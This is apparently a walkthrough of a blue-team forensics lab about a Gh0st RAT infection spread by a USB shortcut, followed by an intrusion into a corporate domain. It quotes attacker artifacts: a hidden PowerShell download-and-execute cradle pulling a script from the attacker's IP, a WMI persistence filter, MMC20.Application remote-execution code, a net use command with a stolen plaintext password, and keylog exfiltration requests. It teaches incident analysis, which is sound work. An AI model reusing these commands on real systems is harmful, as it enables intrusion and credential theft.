# Gh0stNet Intrusion Lab

![image.png](image.png)

# Context

Lab link: [https://cyberdefenders.org/blueteam-ctf-challenges/gh0stnet-intrusion/](https://cyberdefenders.org/blueteam-ctf-challenges/gh0stnet-intrusion/)

Suggested tools: pe-sieve, Wireshark, Registry Explorer, FLOSS/Strings, Splunk, CyberChef, Ghidra, CFF Explorer, FTK Imager, PECmd, Registry Explorer/RECmd, IDA

Tactics: Initial Access, Execution, Persistence, Privilege Escalation, Defense Evasion, Credential Access, Lateral Movement, Collection, Command and Control, Exfiltration

# Scenario

In late May 2026, **Kevin Briggs**, an analyst at the Chicago investment firm **Vireo Financial Group**, attended the FinServ Innovation Summit and picked up a branded giveaway at the "DataVault Analytics" booth: a small USB flash drive along with some stickers

One evening at home he plugged it into his **personal PC** to explore what was on it, he double-clicked what looked like a spreadsheet on the drive. A window flickered and vanished; nothing else seemed to happen, so he thought no more of it. In the background, the disguised launcher had quietly deployed a remote-access trojan that took root on the PC and called out to its operators.

Weeks later, Vireo's security team flagged anomalous activity inside the corporate domain **`VireoFinancial.local`** - a valid account behaving strangely, off-hours, from an unfamiliar source. The trail led back to Kevin, and from there to a home PC nobody had been monitoring. You have been brought in to reconstruct the incident across its two stages: the **initial compromise on Kevin's home PC**, and the **hands-on-keyboard intrusion that followed inside the corporate network**.

You are given three artifacts:

- `homepc.E01` : Disk image of Kevin's home PC [distributed into **homepc-part.E01** through **.E26**].
- `homepc.pcap` : Network capture from the home PC during the infection.
- Splunk logs : Windows Security + Sysmon telemetry from the corporate domain (**DC01**, **FS-01**, **WS-KBRIGGS**).

# Act 1 Initial Access

Q1- A removable USB mass-storage device was the entry point onto the home PC. What friendly name did Windows record for the mounted volume of this device?

Answer: `DATAVAULT`

Reason: On Kevin Briggs' home PC, the malicious USB drive presented itself to Windows as a mass-storage device with the volume friendly name `DATAVAULT`, matching the branding of the "DataVault Analytics" conference booth used as the social-engineering pretext. The examiner recovered this artifact by mounting `homepc.E01` in FTK Imager, loading the `SOFTWARE` hive in Registry Explorer, and inspecting the Windows Portable Devices > Devices bookmark for the `FriendlyName` value tied to the device's entry. This `FriendlyName` string ties the physical device directly to the pretext narrative, corroborating that the drive handed out at the booth is the same device that later mounted on the victim's endpoint. Timestamp for this event is `2026-06-08 17:45:27 UTC`.

![image.png](image%201.png)

![image.png](image%202.png)

Q2- What is the unique serial number that Windows recorded for that USB mass-storage device?

Answer: `8622981030287747118`

Reason: Windows recorded the unique device serial number `8622981030287747118` for the malicious USB mass-storage device in the `USBSTOR` key under the `SYSTEM` hive. We extracted this value using Registry Explorer, corroborating the same insertion event timestamped `2026-06-08 17:45:27` seen in the earlier `DATAVAULT` friendly-name lookup, tying the physical device to the pretext booth device via matching serial and timestamp. This aligns with MITRE ATT&CK technique T1091 (Replication Through Removable Media).

```
Registry Explorer > SYSTEM hive > USBSTOR
Device Name: VendorCo ProductCode USB Device
Serial Number: 8622981030287747118&0
Installed / First Installed / Last Connected: 2026-06-08 17:45:27
```

![image.png](image%203.png)

Q3- Provide the exact UTC date and time the USB device was first connected to the host.

Answer: `2026-06-08 17:45:27`

Reason: The malicious USB mass-storage device first connected to Kevin Briggs' home PC at `2026-06-08 17:45:27 UTC`, per the `USBSTOR` Installed/First Installed timestamps in the `SYSTEM` hive, corroborated one second later by the `LastWrite` time on the Windows Portable Devices\Devices key for the `DATAVAULT` friendly-name entry. The one-second offset is consistent with normal registry write ordering during device enumeration rather than a discrepancy. This supports MITRE ATT&CK technique T1091 (Replication Through Removable Media).

# Act 1 Execution

Q4- The user double-clicked a file on the USB that masqueraded as a spreadsheet and triggered the infection. What is the full path of that file (including drive letter) as recorded in the execution artifact?

Answer: `E:\Q2_BONUS_STRUCTURE.XLSX.LNK`

Reason: Kevin Briggs double-clicked a Windows shortcut file disguised as a spreadsheet, `E:\Q2_BONUS_STRUCTURE.XLSX.LNK`, triggering the infection. The examiner reconstructed this path by parsing Prefetch with PECmd against the mounted `homepc.E01` image, isolating the file-reference entry under the USB volume `{0000000000000000-b0d7b45d}` (versus the `C:` volume `{01dcf3a8b63636aa-9cb64bdf}`), then correlating that volume to drive letter `E:` via the `SYSTEM` hive's `MountedDevices` key, which maps `\DosDevices\E:` to the same `USBSTOR` device instance (`8622981030287747118&0`) confirmed earlier. This supports MITRE ATT&CK technique T1204.002 (User Execution: Malicious File).

Timestamp is pinned as `2026-06-08 17:45:38 UTC` in as the execution timestamp anchor for the malicious .LNK double-click.

```bash
.\PECmd.exe -d 'E:\Windows\Prefetch' --csv 'C:\Users\Administrator\Desktop\Start Here'
 
# Suspicious PF entry for conhost.exe 
.\PECmd.exe -f "E:\Windows\Prefetch\CONHOST.EXE-1F3E9D7E.pf"
72: \VOLUME{0000000000000000-b0d7b45d}\Q2_BONUS_STRUCTURE.XLSX.LNK

Executable name: CONHOST.EXE
Hash: 1F3E9D7E
File size (bytes): 40,336
Version: Windows 10 or Windows 11

Run count: 24
Last run: 2026-06-08 20:18:44
Other run times: 2026-06-08 20:14:41, 2026-06-08 19:58:09, 2026-06-08 19:58:08, 2026-06-08 17:45:38, 2026-06-08 17:45:40, 2026-06-08 16:32:22, 2026-06-03 16:54:37

Volume information:

#0: Name: \VOLUME{0000000000000000-b0d7b45d} Serial: B0D7B45D Created: 1601-01-01 00:00:00 Directories: 0 File references: 0
#1: Name: \VOLUME{01dcf3a8b63636aa-9cb64bdf} Serial: 9CB64BDF Created: 2026-06-03 22:31:25 Directories: 5 File references: 42
```

![image.png](image%204.png)

![image.png](image%205.png)

Q5- The shortcut launched a loader that immediately copied itself into the user's %Temp% directory under a randomized name and ran from there. What is the filename of that copied executable?

Answer: `LPNPYDZ.EXE`

Reason: Following the shortcut's execution at `17:45:38`, the loader copied itself to `C:\Users\Kevin\AppData\Local\Temp\LPNPYDZ.EXE` and executed from that location at `2026-06-08 17:45:42`. Confirmed by parsing the corresponding Prefetch file with `PECmd`, which lists `LPNPYDZ.EXE` as the referenced executable alongside suspicious references to `\GPBOT\ULHFXDAUW.LFU` and `RUNDLL32.EXE`, indicating the payload staged additional components immediately on execution. This is consistent with MITRE ATT&CK technique T1574 (Hijack Execution Flow) for the staged loader behavior, and T1105 (Ingress Tool Transfer) if `ULHFXDAUW.LFU` is confirmed as a downloaded component rather than a bundled one.

```bash
PS C:\Users\Administrator\Desktop\Start Here\Tools\ZimmermanTools\net6> .\PECmd.exe -f "E:\Windows\Prefetch\LPNPYDZ.EXE-C91D643F.pf"

Keywords: temp, tmp

Created on: 2026-06-08 17:45:42
Modified on: 2026-06-08 17:45:42
Last accessed on: 2026-06-08 17:45:42

Executable name: LPNPYDZ.EXE
Hash: C91D643F
File size (bytes): 16,384

Run count: 1
Last run: 2026-06-08 17:45:42

05: \VOLUME{01dcf3a8b63636aa-9cb64bdf}\USERS\KEVIN\APPDATA\LOCAL\TEMP (Keyword True)
12: \VOLUME{01dcf3a8b63636aa-9cb64bdf}\USERS\KEVIN\APPDATA\LOCAL\TEMP\LPNPYDZ.EXE (Executable: True)
```

# Act 1 Payload Analysis

Q6- The loader decrypted and dropped the resident RAT payload to disk as a hidden file. What is its full path (including filename and extension)?

Answer: `C:\GPBOT\ULHFXDAUW.LFU`

Reason: Following execution of the dropped loader `LPNPYDZ.EXE` at `2026-06-08 17:45:42`, it decrypted and wrote the resident Gh0stNet Remote Access Trojan (RAT) payload to disk as a hidden file at `C:\GPBOT\ULHFXDAUW.LFU`. Confirmed this via the file reference recorded in the loader's own Prefetch trace, with the `GPBOT` directory appearing as a top-level path (directory entry `00`) on the `C:` volume alongside the loader's other referenced component, `RUNDLL32.EXE`, staged in the same run.

```bash
.\PECmd.exe -f "E:\Windows\Prefetch\LPNPYDZ.EXE-C91D643F.pf"

29: \VOLUME{01dcf3a8b63636aa-9cb64bdf}\GPBOT\ULHFXDAUW.LFU
```

Q7- Carve that dropped payload from the image and compute its SHA-256 hash. WARNING: the file is a live Gh0st/Farfli DLL - export and handle it only inside an isolated analysis VM.

Answer: `EC6EF50587A847D4A655E9BFC5C1AEE4078005C0774A3E6FA23949CC4D8FBAD3`

Reason: The dropped Gh0st/Farfli RAT payload, hidden at `C:\GPBOT\ULHFXDAUW.LFU`, was carved from the mounted `homepc.E01` image inside the isolated analysis virtual machine (VM) and hashed as `EC6EF50587A847D4A655E9BFC5C1AEE4078005C0774A3E6FA23949CC4D8FBAD3` (SHA-256), computed against the exported file using PowerShell's built-in hashing cmdlet. This hash serves as the unique fingerprint for the payload for static/dynamic analysis with `pe-sieve`, `FLOSS`, or `Ghidra`. This supports MITRE ATT&CK technique T1027 (Obfuscated Files or Information) for the payload's disguised storage.

```powershell
PS E:\gpbot> Get-FileHash .\ulhfxdauw.lfu

Algorithm       Hash                                                                   Path
---------       ----                                                                   ----
SHA256          EC6EF50587A847D4A655E9BFC5C1AEE4078005C0774A3E6FA23949CC4D8FBAD3       E:\gpbot\ulhfxdauw.lfu
```

Q8- `rundll32.exe` loads the payload DLL and calls a single named export. What is the name of that exported function?

Answer: `RAFlush`

Reason: `RUNDLL32.EXE` loads the dropped payload DLL (`C:\GPBOT\ULHFXDAUW.LFU`) and invokes its single named export, `RAFlush`, confirmed via static analysis in Detect It Easy (DIE) by inspecting the Portable Executable (PE) Export Directory Table, which lists ordinal `0001` at Relative Virtual Address (RVA) `00009981` mapped to the export name `RAFlush`. This is a common technique for Gh0st/Farfli-family RATs to disguise their entry point as an innocuous-sounding system function. This supports MITRE ATT&CK technique T1218.011 (System Binary Proxy Execution: Rundll32).

![image.png](image%206.png)

Q9- What is the value NAME the malware created for autostart persistence under the user's Run key?

Answer: `EvtMgr`

Reason: The Gh0stNet malware established autostart persistence by writing a value named `EvtMgr` under the Run key in Kevin Briggs' `NTUSER.DAT` hive (`HKCU\Software\Microsoft\Windows\CurrentVersion\Run`), with data set to `C:\Windows\SysWOW64\rundll32.exe "c:\gpbot\ulhfxdauw.lfu",RAFlush`. This ensures the dropped RAT DLL reloads via `RUNDLL32.EXE` and re-invokes its `RAFlush` export on every user logon. The examiner recovered this by loading Kevin's `NTUSER.DAT` hive in Registry Explorer and inspecting the Run key. This supports MITRE ATT&CK technique T1547.001 (Registry Run Keys / Startup Folder).

![image.png](image%207.png)

Q10- What is the PE compilation timestamp (`TimeDateStamp`) of the dropped payload DLL, in UTC?

Answer: `2015-10-15 05:05:05`

Reason: The Portable Executable (PE) header of the dropped Gh0st/Farfli payload DLL (`C:\GPBOT\ULHFXDAUW.LFU`) reports a `TimeDateStamp` compiler value of `2015-10-15 05:05:05 UTC`, extracted via PEStudio's Stamp view. This decade-old compilation date is consistent with the Gh0st RAT family's known lineage, whose original source code and common builder variants date back to the mid-2010s and remain widely reused and repurposed by threat actors today.

![image.png](image%208.png)

Q11- Standard compiler/MFC builds do not produce it, but the payload DLL's PE carries one extra, non-standard section that is a hallmark of this RAT family. What is the name of that section?

Answer: `sk`

Reason: The dropped payload DLL's PE section table contains a non-standard section named `sk` alongside the expected `.code`, `.text`, and `.rsrc` sections, identified via PEStudio's Sections view. This extra section is a documented hallmark of the Gh0st RAT family (and its Farfli/Gh0stNet derivatives), historically used to store encrypted configuration data or embedded resources outside the standard PE layout, distinguishing the binary from a legitimate Microsoft Foundation Class (MFC) or standard-compiler build. This supports MITRE ATT&CK technique T1027 (Obfuscated Files or Information).

```
pestudio > Sections
0: .code
1: .text
2: .rsrc
3: sk  <- non-standard, Gh0st RAT hallmark
```

![image.png](image%209.png)

# Act 1 Command and Control

Q12- What is the primary hardcoded HTTP beacon C2 the RAT used (IP address and port)?

Answer: `107.163.56.250:18963`

Reason: The primary hardcoded HTTP beacon Command and Control (C2) address used by the Gh0stNet RAT payload (`C:\GPBOT\ULHFXDAUW.LFU`, SHA-256 `EC6EF50587A847D4A655E9BFC5C1AEE4078005C0774A3E6FA23949CC4D8FBAD3`) is `107.163.56.250:18963`. Network capture evidence in `homepc.pcap` shows a completed TCP handshake between the infected host (`192.168.137.50`) and this address, followed by a successful `GET /main.php HTTP/1.1` request and `200 OK` response. VirusTotal's behavioral detonation data for the identical file hash corroborates this, listing the address alongside two additional fallback C2 addresses on the same subnet, `107.163.56.249:18530` and `107.163.56.251:6658`, the latter also recovered separately via static strings analysis of the binary.

Q13- What is the full User-Agent string sent by that primary `/main.php` beacon channel?

Answer: `Mozilla/5.0 (Windows; U; Windows NT 6.1; zh-CN; rv:1.9.2.15) Gecko/20110303 Firefox/3.6.15`

Reason: The primary `/main.php` beacon request to `107.163.56.250:18963` sent the `User-Agent` string `Mozilla/5.0 (Windows; U; Windows NT 6.1; zh-CN; rv:1.9.2.15) Gecko/20110303 Firefox/3.6.15`, extracted from the HTTP GET request headers in `homepc.pcap` (frame `153708`). This hardcoded, dated Firefox 3.6.15/Windows 7 User-Agent string with a `zh-CN` (Chinese, Simplified) locale tag is a spoofed value baked into the malware rather than a real installed browser, consistent with Gh0st RAT's documented Chinese-language origin.

```bash
Wireshark frame 153708	395.037704	192.168.137.50	107.163.56.250	HTTP	237	GET /main.php HTTP/1.1 
-> Hypertext Transfer Protocol
    GET /main.php HTTP/1.1\r\n
        [Expert Info (Chat/Sequence): GET /main.php HTTP/1.1\r\n]
        Request Method: GET
        Request URI: /main.php
        Request Version: HTTP/1.1
    User-Agent: Mozilla/5.0 (Windows; U; Windows NT 6.1; zh-CN; rv:1.9.2.15) Gecko/20110303 Firefox/3.6.15\r\n
    Host: 107.163.56.250:18963\r\n
    Cache-Control: no-cache\r\n
    \r\n
    [Full request URI: http://107.163.56.250:18963/main.php]
    [HTTP request 1/1]
    [Response in frame: 153710]
```

Q14- The RAT used a separate HTTP channel specifically to exfiltrate captured keystrokes. What is the endpoint of that keylog channel (IP address and port)?

Answer: `107.163.241.226:16300`

Reason: The Gh0stNet RAT exfiltrated captured keystrokes over a dedicated HTTP channel to `107.163.241.226:16300`, distinct from the primary `/main.php` beacon infrastructure on the `107.163.56.0/24` subnet. This was identified in `homepc.pcap` via a `GET /wd.asp?oq=...` request (frame `168132`) carrying an encoded data blob in the `oq` parameter, with the server responding `200 OK`. The endpoint path (`wd.asp`, consistent with a "watchdog" or keylogger-buffer naming convention) and separate destination Internet Protocol (IP) address and port confirm this RAT module operates on infrastructure isolated from its command check-in channel, a common design in modular Gh0st-family payloads to segregate data exfiltration from tasking traffic. This supports MITRE ATT&CK technique T1056.001 (Input Capture: Keylogging) for the collection, and T1041 (Exfiltration Over C2 Channel) for the transport.

```bash
ip.addr == 107.163.0.0/16 && http

No.	Time	Source	Destination	Protocol	Length	Info
168132	2026-06-08 17:48:02.065845	192.168.137.50	107.163.241.226	HTTP	250	GET /wd.asp?oq=mtaUmtaUmteUotGGlsbszw1VDguGrgvZA3rVCcbdB25Uzwn0Aw9Uls0TlvTDvxnLCJiWmJzBrv0@ HTTP/1.1 
152994	2026-06-08 17:46:42.278751	192.168.137.50	107.163.56.249	HTTP	224	GET //joy.asp?sid=mdGWmdi3qZfcody5Fe5vteX8v2LUicbtudb8mtaXnteZmZG@ HTTP/1.1 
153708	2026-06-08 17:46:46.328103	192.168.137.50	107.163.56.250	HTTP	237	GET /main.php HTTP/1.1 
153709	2026-06-08 17:46:46.328419	192.168.137.50	107.163.56.250	HTTP	237	GET /main.php HTTP/1.1 
155005	2026-06-08 17:46:49.365622	192.168.137.50	107.163.56.250	HTTP	237	GET /main.php HTTP/1.1 
152995	2026-06-08 17:46:42.280498	107.163.56.249	192.168.137.50	HTTP	165	HTTP/1.1 200 OK  (text/html)
153710	2026-06-08 17:46:46.329306	107.163.56.250	192.168.137.50	HTTP	165	HTTP/1.1 200 OK  (text/html)
153712	2026-06-08 17:46:46.329440	107.163.56.250	192.168.137.50	HTTP	165	HTTP/1.1 200 OK  (text/html)
155006	2026-06-08 17:46:49.366755	107.163.56.250	192.168.137.50	HTTP	165	HTTP/1.1 200 OK  (text/html)
168133	2026-06-08 17:48:02.067113	107.163.241.226	192.168.137.50	HTTP	165	HTTP/1.1 200 OK  (text/html)
```

# Act 1 Credential Theft

Q15- The keylogger captures credentials typed into RDP sessions and exfiltrates them to its keylog C2 as a single HTTP GET parameter. What is the full encoded value it exfiltrated from this host?

Answer: `mtaUmtaUmteUotGGlsbszw1VDguGrgvZA3rVCcbdB25Uzwn0Aw9Uls0TlvTDvxnLCJiWmJzBrv0@`

Reason: The Gh0stNet keylogger module exfiltrated credentials typed into a Remote Desktop Protocol (RDP) session on the home PC by encoding the captured keystrokes as a single HTTP GET parameter to its dedicated keylog C2 channel (`107.163.241.226:16300`), transmitted in the `oq` parameter of the request identified in `homepc.pcap` (frame `168132`). The full encoded value is `mtaUmtaUmteUotGGlsbszw1VDguGrgvZA3rVCcbdB25Uzwn0Aw9Uls0TlvTDvxnLCJiWmJzBrv0@`, which does not decode as standard or URL-safe Base64, indicating the RAT uses a custom encoding scheme for this data rather than a widely-recognized standard.

Q16- That value is obfuscated, not plaintext - a straight Base64 decode yields garbage. Using the payload DLL you carved from the disk image, locate the routine that builds this exfil parameter, recover the encoding it applies, and use it to decode the captured value. What is the full decoded keylog record?

Answer: `10.10.11.98 - Remote Desktop Connection----[]User2026[E]`

Reason: Following the shortcut string `wd.asp?oq=` from the prior pcap capture, the examiner located and traced the corresponding function in the malware through Ghidra: a `sprintf`-style call assembles a plaintext keylog record (`"%s----[%s]%s"`) into a buffer, passed to a scrambler function that runs it through a standard Base64 encoder, then performs a character-by-character post-processing pass, replacing the `=` padding character with `@` and routing every letter through one of two function calls depending on its case. These calls resolve into `msvcrt.dll`'s address space (verified via Process Explorer's live module list) and correspond to the literal strings `tolower`/`toupper` found elsewhere in the binary, indicating a case-flip operation. Reversing this chain, restoring `=` padding, swapping case back, and standard Base64 decoding, against the captured value produced a coherent plaintext record confirming the malware captured an RDP login to a target host.

```
Decoded keylog record:
10.10.11.98 - Remote Desktop Connection----[]User2026[E]

Reversal recipe (CyberChef):
1. Find/Replace: @ -> =
2. Swap Case
3. From Base64

Corroborating evidence:
- msvcrt.dll base (Process Explorer): 0x751F0000
- DAT_1000f1d4 = 0x75222540 (msvcrt.dll+0x32540)
- DAT_1000f200 = 0x752226F0 (msvcrt.dll+0x326F0)
- Literal strings "tolower"/"toupper" present in binary
```

```c
int __cdecl FUN_10007003(int param_1)   // the "scrambler" function — takes address of plaintext record
{
    char cVar1;
    undefined1 uVar2;
    int iVar3;
    uint uVar4;
    uint uVar5;
    int local_8;                        // will hold pointer to the Base64-encoded output

    iVar3 = FUN_1000e104();             // get length of the raw plaintext input
    FUN_10006f36(param_1, iVar3, &local_8);  // ENCODE: standard Base64 encoder, writes result into local_8

    uVar5 = 0;                          // loop counter, start at position 0
    iVar3 = FUN_1000e104();             // get length of the newly Base64-encoded output

    if (iVar3 != 0) {
        do {
            if (*(char *)(local_8 + uVar5) == '=') {
                *(char *)(local_8 + uVar5) = '@';   // SCRAMBLE STEP 1: '=' padding becomes '@'
            }
            cVar1 = *(char *)(uVar5 + local_8);

            if ((cVar1 < 'a') || ('z' < cVar1)) {          // character is NOT lowercase a-z
                if (('@' < cVar1) && (cVar1 < '[')) {       // character IS uppercase A-Z
                    uVar2 = (*DAT_1000f1d4)((int)cVar1);    // <-- UNKNOWN function #1, applied to uppercase letters, since DAT_1000f1d4 has the msvcrt.dll address space, mostly certainly text manipulation (toupper)
                    goto LAB_10007067;
                }
                // else: digit, +, / — left completely untouched
            }
            else {                                          // character IS lowercase a-z
                uVar2 = (*DAT_1000f200)((int)cVar1);        // <-- UNKNOWN function #2, applied to lowercase letters, since DAT_1000f200 has the msvcrt.dll address space, mostly certainly text manipulation (tolower)
LAB_10007067:
                *(undefined1 *)(uVar5 + local_8) = uVar2;   // write the transformed character back
            }
            uVar5 = uVar5 + 1;
            uVar4 = FUN_1000e104();
        } while (uVar5 < uVar4);   // repeat for every character in the encoded string
    }
    return local_8;   // return pointer to the fully scrambled string
}
```

![image.png](image%2010.png)

Q17- The decoded keylog record shows an EMPTY username field, yet the attacker still obtained a full domain username for the targeted RDP host. Recover that full domain username from a disk artifact.

Answer: `VireoFinancial\kbriggs`

Reason: The full domain username associated with the RDP connection attempt was recovered from a disk artifact rather than the empty keylog capture. Registry Explorer on Kevin Briggs' `NTUSER.DAT` hive shows a `UsernameHint` value under `Terminal Server Client\Servers\10.10.11.98` of `VireoFinancial\kbriggs`, timestamped `2026-06-08 17:46:40`, seconds after the RDP session was observed in `homepc.pcap`. This indicates the username was typed into the RDP client when connecting to that host, though the artifact reflects an attempted login rather than independently confirmed successful authentication.

![image.png](image%2011.png)

## Terminal Server Client Username Enumeration

Forensic technique for enumerating RDP connection history and associated usernames from `HKCU\Software\Microsoft\Terminal Server Client\Servers\<host>`, specifically the `UsernameHint` value per server subkey. Each subkey represents a distinct RDP destination (MRU-based, per-user), with the hint reflecting the username typed at connection time rather than a verified successful authentication. Useful for reconstructing lateral movement targets and account usage from a single compromised endpoint without relying on network capture, as seen in the image above.

# Act 2 Initial Access

Q18- Using the stolen credential, the attacker authenticated into the corporate workstation WS-KBRIGGS over RDP. What is the source IP address of that logon?

Answer: `18.156.120.252`

Reason: Using the stolen credential, the attacker authenticated into the corporate workstation `WS-KBRIGGS` over RDP from source IP `18.156.120.252`. Splunk query against Event ID `4624` for `host="WS-KBRIGGS"` and `Target_User_Name=kbriggs` returned four logon events between `17:06:18` and `17:06:25` on `2026-06-16`, all using the `Negotiate` authentication package under the `VIREOFINANCIAL` domain. The Logon Type `3` event at `17:06:18` (with no `src_ip` recorded) reflects the Network Level Authentication (NLA) credential validation step, followed by two Logon Type `7` events at `17:06:24` carrying the source IP `18.156.120.252`, and a final Logon Type `7` at `17:06:25` with no `src_ip`. The Type `7` classification indicates the attacker reconnected to an existing disconnected session on `WS-KBRIGGS` rather than establishing a fresh interactive logon.

```sql
SPL query: index=* EventID=4624 host="WS-KBRIGGS" Target_User_Name=kbriggs
| table _time, AuthenticationPackageName, src_ip, Logon_Type, TargetDomainName

_time                    AuthenticationPackageName  src_ip            Logon_Type  TargetDomainName
2026-06-16 17:06:25      Negotiate                  -                 7           VIREOFINANCIAL
2026-06-16 17:06:24      Negotiate                  18.156.120.252    7           VIREOFINANCIAL
2026-06-16 17:06:24      Negotiate                  18.156.120.252    7           VIREOFINANCIAL
2026-06-16 17:06:18      Negotiate                  -                 3           VIREOFINANCIAL
```

# Act 2 Credential Access

Q19- From the RDP session the attacker searched SYSVOL for stored Group Policy Preferences credentials and read one XML file. What is the filename of that file?

Answer: `Groups.xml`

Reason: From the RDP session on `WS-KBRIGGS`, the attacker searched `SYSVOL` for stored Group Policy Preferences credentials and read `Groups.xml`. Splunk query against Event ID `5145` on `host="DC01"` filtered to `SubjectUserName=kbriggs` shows the `RelativeTargetName` field resolving to `VireoFinancial.local\Policies\{15F2AEEC-D1E7-4500-BAEA-4AC15ADEDFF6}\Machine\Preferences\Groups\Groups.xml` at `2026-06-16 17:51:59`, logged four times in the same second, consistent with the sequence of access checks (open, read data, query attributes, close) performed during a single file access.

```powershell
index=* host="DC01" EventID=5145 SubjectUserName=kbriggs
| table  _time, RelativeTargetName
```

![image.png](image%2012.png)

Q20- What is the GUID of the Group Policy Object whose `SYSVOL` path contained that GPP file?

Answer: `{15F2AEEC-D1E7-4500-BAEA-4AC15ADEDFF6}`

Reason: The Group Policy Object (GPO) whose `SYSVOL` path contained the GPP file is `{15F2AEEC-D1E7-4500-BAEA-4AC15ADEDFF6}`, extracted directly from the `RelativeTargetName` field of the `5145` event recovered in the prior step: `VireoFinancial.local\Policies\{15F2AEEC-D1E7-4500-BAEA-4AC15ADEDFF6}\Machine\Preferences\Groups\Groups.xml`. Every GPO stored in `SYSVOL` lives under `Policies\{GUID}\`, so this identifier ties the exposed `Groups.xml` back to a specific policy object in `VireoFinancial.local`, and can be cross-referenced against Group Policy Management on `DC01` to identify the GPO's display name and linked Organizational Units (OUs).

Q21- Identify the local administrator account the attacker recovered from that GPP credential and reused, and the cleartext password.

Answer: `vf-helpdesk:Admin@2026`

Reason: The attacker recovered the local administrator account `vf-helpdesk` and cleartext password `Admin@2026` from the decrypted GPP credential and reused it to authenticate against `FS-01`. Sysmon Event ID `1` (`ProcessCreate`) on `WS-KBRIGGS` captured the command line at `2026-06-16 18:55:16`: `"C:\Windows\system32\net.exe" use \\10.10.11.173\C$ /user:FS-01\vf-helpdesk Admin@2026`, showing the attacker mapping the administrative share `C$` on `10.10.11.173` (`FS-01`) using the `net use` command with the credential embedded directly on the command line in plaintext. This confirms both the credential recovered from `Groups.xml` and its subsequent reuse for lateral movement from `WS-KBRIGGS` to `FS-01`. 

```sql
index=* host="WS-KBRIGGS" EventID=1 NOT "*beat*" "net.exe"
| table  _time, Image, CommandLine
```

![image.png](image%2013.png)

# Act 2 Persistence

Q22- The attacker installed fileless persistence via a permanent WMI event subscription. What is the name of the event CONSUMER that was created?

Answer: `SystemPerfConsumer`

Reason: The attacker registered a fileless Windows Management Instrumentation (WMI) persistence subscription in three linked steps on `WS-KBRIGGS` within seconds of each other at `2026-06-16 18:50:08-18:50:16`. 

- Sysmon Event ID `19` (WmiEventFilter creation) registered the filter `SystemPerfMonitor` in the `root\cimv2` namespace with the WMI Query Language (WQL) query `SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' AND TargetInstance.SystemUpTime >= 200 AND TargetInstance.SystemUpTime < 320`, a trigger disguised as performance monitoring that fires once, roughly 3-5 minutes after boot, based on system uptime.
- Sysmon Event ID `20` (WmiEventConsumer creation) registered the consumer `SystemPerfConsumer`, the object responsible for executing an action when the filter condition is met.
- Sysmon Event ID `21` (WmiEventConsumerToFilter) recorded the binding linking `CommandLineEventConsumer.Name="SystemPerfConsumer"` to the `SystemPerfMonitor` filter, completing the subscription chain and confirming the consumer type as a `CommandLineEventConsumer`, meaning it directly executes an OS command line when triggered.

Together these three events represent the complete registration of a permanent WMI event subscription designed to survive reboots and execute without a scheduled task, service, or file-based artifact.

```c
index=* (EventID=19 OR EventID=20 OR EventID=21) source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"
|table  _time, EventID, Operation, EventNamespace, Name, Query, Consumer, host
```

![image.png](image%2014.png)

Q23- What is the full URL that the WMI consumer downloads and executes when it fires?

Answer: `hxxp://18.156.120.252:8080/update.ps1`

Reason: The `SystemPerfConsumer` `CommandLineEventConsumer` executes a hidden, no-profile PowerShell download cradle: `powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://18.156.120.252:8080/update.ps1')"`, captured in the `Destination` field of the same Sysmon Event ID `20` record identified for the consumer-creation step. The source IP, `18.156.120.252:8080`, matches the attacker's earlier RDP logon onto `WS-KBRIGGS`, tying this infrastructure to both interactive access and payload staging. The `-nop`/`-w hidden` flags combined with `IEX`/`DownloadString` execute `update.ps1`'s contents directly in memory without writing it to disk.

```c
index=* EventID=20 source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"
|table  _time, EventID, Operation, EventNamespace, Name, Destination
```

![image.png](image%2015.png)

## COM and DCOM Object Model Fundamentals

**COM** is a language-neutral binary contract for objects: any language that can call through a vtable (function-pointer table) can use any COM object, regardless of what built it. Core pieces:

- **Interface** — a fixed, numbered set of function pointers a class promises to implement. Immutable once published; new versions require a new interface. Every interface inherits `IUnknown` (`QueryInterface`, `AddRef`/`Release`) for capability discovery and reference-counted lifetime.
- **Class** — a concrete implementation, identified by a permanent `CLSID` (GUID), optionally aliased to a human-readable `ProgID` (e.g. `Excel.Application`) via the Registry.
- **Registration** — `HKCR\CLSID\{guid}` records which DLL/EXE implements a `CLSID` and how to load it.
- **Activation** — `CoCreateInstance` asks the runtime for an instance of `CLSID` X implementing interface Y; the caller only ever sees the interface, never the class.
- **Server types** — in-process (DLL, same process), local (separate EXE, same machine), remote (different machine — DCOM territory).

**Marshaling** packages a method call (which method, what args) across a process/machine boundary and ships the return value back, transparently, via proxy (caller side) and stub (object side). Marshaling = translating a function call into a message that can survive being sent somewhere else, then translating it back.

**DCOM** = COM + network transport. Same object model, same `CoCreateInstance` call pattern, the only difference is where the implementation physically executes. Rides on MS-RPC/DCE-RPC: port `135` for endpoint-mapper negotiation, then a dynamic high port for actual traffic. Each class gets an `AppID` entry governing `LaunchPermission`, `AccessPermission`, and authentication level (packet / packet integrity / packet privacy).

**Successors:** COM+ (transactions, pooling, role-based security), .NET (superseded COM for new dev but keeps COM Interop), WinRT (modernized COM dialect under UWP).

**Mental model:** COM is `vtables` + GUIDs + Registry lookup; DCOM bolts a transparent network transport underneath so the object can live on another machine without the caller's code changing at all.

**Security Implication:** This same transparency is what makes DCOM a lateral movement primitive (T1021.003) — `MMC20.Application`, `ShellWindows`, and `ShellBrowserWindow` are the classic abused CLSIDs for remote code execution via DCOM, since `AccessPermission` on many built-in AppIDs is looser than admins expect.

# Act 2 Lateral Movement

Q24- The attacker moved to the file server FS-01 without PsExec or scheduled tasks, by instantiating a DCOM object remotely. What is the ProgID of the DCOM object used, and what numeric logon type did the resulting authentication to FS-01 produce?

Answer: `MMC20.Application`, `3`

Reason: The attacker moved laterally to `FS-01` without PsExec or a scheduled task by remotely instantiating the `MMC20.Application` DCOM object. This is confirmed verbatim in a PowerShell Script Block Logging event (`EventID 4104`) on `WS-KBRIGGS` at `2026-06-16 18:55:45`: `[activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application", $target))`, followed by `.Document.ActiveView.ExecuteShellCommand()`.

